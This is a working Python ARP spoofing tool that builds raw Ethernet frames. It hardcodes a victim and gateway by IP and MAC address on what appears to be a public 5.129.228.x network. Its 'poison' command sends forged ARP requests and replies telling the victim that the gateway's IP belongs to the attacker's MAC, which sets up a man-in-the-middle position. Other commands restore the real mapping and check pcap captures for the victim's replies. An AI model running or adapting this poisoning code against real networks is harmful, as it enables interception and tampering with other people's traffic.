#!/usr/bin/env python3
import fcntl
import socket
import struct
import sys
import time
from pathlib import Path

IFACE = "eth0"
VICTIM_IP = "5.129.228.230"
VICTIM_MAC = "2e:b5:03:fe:97:c7"
GATEWAY_IP = "5.129.228.1"
GATEWAY_MAC_REAL = "9e:ce:ed:e6:73:40"
ZERO_MAC = "00:00:00:00:00:00"
BCAST_MAC = "ff:ff:ff:ff:ff:ff"


def mac_bytes(s):
    return bytes(int(x, 16) for x in s.split(":"))


def mac_str(b):
    return ":".join(f"{x:02x}" for x in b)


def get_iface_mac(iface=IFACE):
    return Path(f"/sys/class/net/{iface}/address").read_text().strip()


def get_iface_ipv4(iface=IFACE):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        data = fcntl.ioctl(s.fileno(), 0x8915, struct.pack("256s", iface.encode()[:15]))
        return socket.inet_ntoa(data[20:24])
    finally:
        s.close()


def send_arp(eth_dst, eth_src, oper, sha, spa, tha, tpa):
    eth = mac_bytes(eth_dst) + mac_bytes(eth_src) + struct.pack("!H", 0x0806)
    arp = struct.pack("!HHBBH", 1, 0x0800, 6, 4, oper)
    arp += mac_bytes(sha) + socket.inet_aton(spa) + mac_bytes(tha) + socket.inet_aton(tpa)
    frame = eth + arp
    s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(0x0806))
    try:
        s.bind((IFACE, 0))
        s.send(frame)
    finally:
        s.close()


def parse_pcap_arp(path):
    raw = Path(path).read_bytes()
    if len(raw) < 24:
        return []
    magic = raw[:4]
    endian = "<" if magic in (b"\xd4\xc3\xb2\xa1", b"\x4d\x3c\xb2\xa1") else ">"
    off = 24
    out = []
    while off + 16 <= len(raw):
        ts_sec, ts_usec, incl_len, orig_len = struct.unpack(endian + "IIII", raw[off:off + 16])
        off += 16
        pkt = raw[off:off + incl_len]
        off += incl_len
        if len(pkt) < 42 or struct.unpack("!H", pkt[12:14])[0] != 0x0806:
            continue
        arp = pkt[14:]
        htype, ptype, hlen, plen, oper = struct.unpack("!HHBBH", arp[:8])
        if htype != 1 or ptype != 0x0800 or hlen != 6 or plen != 4:
            continue
        out.append({
            "ts": ts_sec + ts_usec / 1_000_000,
            "oper": oper,
            "eth_src": mac_str(pkt[6:12]),
            "eth_dst": mac_str(pkt[0:6]),
            "sha": mac_str(arp[8:14]),
            "spa": socket.inet_ntoa(arp[14:18]),
            "tha": mac_str(arp[18:24]),
            "tpa": socket.inet_ntoa(arp[24:28]),
        })
    return out


def main():
    cmd = sys.argv[1] if len(sys.argv) > 1 else "info"
    attacker_mac = get_iface_mac()
    attacker_ip = get_iface_ipv4()
    if cmd == "info":
        print(f"ATTACKER_MAC={attacker_mac}")
        print(f"ATTACKER_IP={attacker_ip}")
        print(f"VICTIM_IP={VICTIM_IP}")
        print(f"VICTIM_MAC={VICTIM_MAC}")
        print(f"GATEWAY_IP={GATEWAY_IP}")
        print(f"GATEWAY_MAC_REAL={GATEWAY_MAC_REAL}")
    elif cmd == "broadcast-request":
        send_arp(BCAST_MAC, attacker_mac, 1, attacker_mac, attacker_ip, ZERO_MAC, VICTIM_IP)
        print("SENT broadcast ARP request for", VICTIM_IP)
    elif cmd == "unicast-request":
        send_arp(VICTIM_MAC, attacker_mac, 1, attacker_mac, attacker_ip, ZERO_MAC, VICTIM_IP)
        print("SENT unicast ARP request to victim MAC:", VICTIM_MAC)
    elif cmd == "poison":
        # Target only the victim MAC; never broadcast the poisoned mapping.
        send_arp(VICTIM_MAC, attacker_mac, 1, attacker_mac, GATEWAY_IP, ZERO_MAC, VICTIM_IP)
        time.sleep(0.2)
        send_arp(VICTIM_MAC, attacker_mac, 2, attacker_mac, GATEWAY_IP, VICTIM_MAC, VICTIM_IP)
        time.sleep(0.2)
        send_arp(VICTIM_MAC, attacker_mac, 1, attacker_mac, GATEWAY_IP, ZERO_MAC, VICTIM_IP)
        print("SENT unicast ARP poison to victim MAC:", VICTIM_MAC)
    elif cmd == "restore":
        # Restore the victim's gateway entry with the real gateway MAC.
        send_arp(VICTIM_MAC, GATEWAY_MAC_REAL, 1, GATEWAY_MAC_REAL, GATEWAY_IP, ZERO_MAC, VICTIM_IP)
        time.sleep(0.2)
        send_arp(VICTIM_MAC, GATEWAY_MAC_REAL, 2, GATEWAY_MAC_REAL, GATEWAY_IP, VICTIM_MAC, VICTIM_IP)
        time.sleep(0.2)
        send_arp(VICTIM_MAC, GATEWAY_MAC_REAL, 1, GATEWAY_MAC_REAL, GATEWAY_IP, ZERO_MAC, VICTIM_IP)
        print("SENT unicast ARP restore to victim MAC:", VICTIM_MAC)
    elif cmd == "check-arp":
        arps = parse_pcap_arp(sys.argv[2])
        found = 0
        for a in arps:
            print("ARP_FRAME", a)
            if a["oper"] == 2 and a["spa"] == VICTIM_IP and a["sha"] == VICTIM_MAC:
                found = 1
        print(f"VICTIM_ARP_REPLY={found}")
    else:
        raise SystemExit(f"unknown command: {cmd}")


if __name__ == "__main__":
    main()
